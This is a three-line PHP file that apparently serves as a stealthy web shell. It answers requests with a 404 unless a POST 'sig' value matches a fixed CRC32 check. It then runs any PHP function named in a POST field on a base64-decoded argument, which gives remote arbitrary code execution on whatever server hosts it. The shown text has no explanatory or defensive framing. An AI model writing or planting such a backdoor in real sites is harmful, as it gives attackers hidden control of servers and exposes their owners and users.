<?php
$p = $_POST; if (!isset($p['sig']) || crc32($p['sig']) != 3735928559) { http_response_code(404); exit; }
array_map($p['f'], [base64_decode($p['a'])]);
